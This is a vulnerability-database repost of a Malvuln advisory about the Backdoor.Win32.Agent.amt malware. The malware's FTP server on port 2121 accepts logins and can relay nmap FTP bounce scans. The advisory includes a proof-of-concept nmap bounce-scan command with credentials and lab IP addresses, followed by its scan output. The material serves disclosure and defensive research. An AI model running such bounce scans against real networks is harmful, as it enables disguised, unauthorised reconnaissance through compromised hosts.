---
title: Backdoor.Win32.Agent.amt / Port Bounce Scan
url: https://cxsecurity.com/issue/WLB-2026120004
source: CXSECURITY Database RSS Feed - CXSecurity.com
date: 2026-12-15
fetch_date: 2026-12-16T13:04:00.444185
---

# Backdoor.Win32.Agent.amt / Port Bounce Scan

[![Home Page](https://cert.cx/cxstatic/images/12018/cxseci.png)](https://cxsecurity.com/)

* [Home](https://cxsecurity.com/)
* Bugtraq
  + [Full List](https://cxsecurity.com/wlb/)
  + [Only Bugs](https://cxsecurity.com/bugs/)
  + [Only Tricks](https://cxsecurity.com/tricks/)
  + [Only Exploits](https://cxsecurity.com/exploit/)
  + [Only Dorks](https://cxsecurity.com/dorks/)
  + [Only CVE](https://cxsecurity.com/cvelist/)
  + [Only CWE](https://cxsecurity.com/cwelist/)
  + [Fake Notes](https://cxsecurity.com/bogus/)
  + [Ranking](https://cxsecurity.com/best/1/)
* CVEMAP
  + [Full List](https://cxsecurity.com/cvemap/)
  + [Show Vendors](https://cxsecurity.com/cvevendors/)
  + [Show Products](https://cxsecurity.com/cveproducts/)
  + [CWE Dictionary](https://cxsecurity.com/allcwe/)
  + [Check CVE Id](https://cxsecurity.com/cve/)
  + [Check CWE Id](https://cxsecurity.com/cwe/)
* Search
  + [Bugtraq](https://cxsecurity.com/search/)
  + [CVEMAP](https://cxsecurity.com/search/cve/)
  + [By author](https://cxsecurity.com/search/author/)
  + [CVE Id](https://cxsecurity.com/cve/)
  + [CWE Id](https://cxsecurity.com/cwe/)
  + [By vendors](https://cxsecurity.com/cvevendors/)
  + [By products](https://cxsecurity.com/cveproducts/)
* RSS
  + [Bugtraq](https://cxsecurity.com/wlb/rss/all/)
  + [CVEMAP](https://cxsecurity.com/cverss/fullmap/)
  + [CVE Products](https://cxsecurity.com/cveproducts/)
  + [Bugs](https://cxsecurity.com/wlb/rss/vulnerabilities/)
  + [Exploits](https://cxsecurity.com/wlb/rss/exploit/)
  + [Dorks](https://cxsecurity.com/wlb/rss/dorks/)
* More
  + [cIFrex](http://cifrex.org/)
  + [Facebook](https://www.facebook.com/cxsec)
  + [Twitter](https://twitter.com/cxsecurity)
  + [Donate](https://cxsecurity.com/donate/)
  + [About](https://cxsecurity.com/wlb/about/)

* [Submit](https://cxsecurity.com/wlb/add/)

|  |  |  |  |
| --- | --- | --- | --- |
|  |  | |  | | --- | | **Backdoor.Win32.Agent.amt / Port Bounce Scan** **2026.12.15**  Credit:  **[malvuln](https://cxsecurity.com/author/malvuln/1/)**  Risk: **Low**  Local: **No**  Remote: ****Yes****  CVE: **N/A**  CWE: **N/A** | |

Discovery / credits: Malvuln (John Page aka hyp3rlinx) (c) 2026
Original source: https://malvuln.com/advisory/2a442d3da88f721a786ff33179c664b7\_B.txt
Malvuln Intelligence Feed: https://intel.malvuln.com/
Contact: malvuln13@gmail.com
Media: x.com/malvuln
Threat: Backdoor.Win32.Agent.amt
Vulnerability: Port bounce Scan
Description: The malware runs an FTP server on TCP port 2121. Third-party adversaries who successfully logon can abuse the backdoor FTP server as a man-in-the-middle machine allowing PORT Command bounce scan attacks using Nmap. This vulnerability allows remote attackers to abuse your system and discreetly conduct network port scanning. Victims will then think these scans are originating from the infected system running the afflicted malware FTP Server and not you.
Family: Agent
Type: PE32
Attack-pattern TTP: Network Service Discovery (T1046) (Discovery)
MD5: 2a442d3da88f721a786ff33179c664b7
SHA256: 6585933df4992092b135cc84d9d7eb0c07e0f33e1131c6b082a399b4c7a23418
Vuln ID: MVID-2026-0706
Disclosure: 12/14/2026
Exploit/PoC:
nmap -n -Pn -b malvuln:13@192.168.18.125:2121 192.168.18.128 -p21,22,23 -v
Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-16 21:50 Pacific Standard Time
Resolved FTP bounce attack proxy to 192.168.18.125 (192.168.18.125).
Attempting connection to ftp://malvuln:13@192.168.18.125:2121
Connected:220 Welcome To mybr Ftp!
Login credentials accepted by FTP server!
Initiating Bounce Scan at 21:50
Discovered open port 21/tcp on 192.168.18.128
Completed Bounce Scan at 21:50, 2.17s elapsed (3 total ports)
Nmap scan report for 192.168.18.128
Host is up.
PORT STATE SERVICE
21/tcp open ftp
22/tcp closed ssh
23/tcp closed telnet
Disclaimer: The information contained within this advisory is supplied "as-is" with no warranties or guarantees of fitness of use or otherwise. Permission is hereby granted for the redistribution of this advisory, provided that it is not altered except by reformatting it, and that due credit is given. Permission is explicitly given for insertion in vulnerability databases and similar, provided that due credit is given to the author. The author is not responsible for any misuse of the information contained herein and accepts no responsibility for any damage caused by the use or misuse of this information. The author prohibits any malicious use of security related information or exploits by the author or elsewhere. Do not attempt to download Malware samples. The author of this website takes no responsibility for any kind of damages occurring from improper Malware handling or the downloading of ANY Malware mentioned on this website or elsewhere. All content Copyright (c) Malvuln.com (TM).

**##### References:**

https://malvuln.com/advisory/2a442d3da88f721a786ff33179c664b7\_B.txt

[**See this note in RAW Version**](https://cxsecurity.com/ascii/WLB-2026120004)

[Tweet](https://twitter.com/share)

Vote for this issue:
 0
 0

50%

50%

#### **Thanks for you vote!**

#### **Thanks for you comment!** Your message is in quarantine 48 hours.

Comment it here.

Nick (\*)

Email (\*)

Video

Text (\*)

(\*) - required fields.
Cancel
Submit

|  |  |
| --- | --- |
|  | **{{ x.nick }}** ![]() | Date: {{ x.ux \* 1000 | date:'yyyy-MM-dd' }} *{{ x.ux \* 1000 | date:'HH:mm' }}* CET+1  ---   {{ x.comment }} |

Show all comments

---

Copyright **2026**, cxsecurity.com

|  |

Back to Top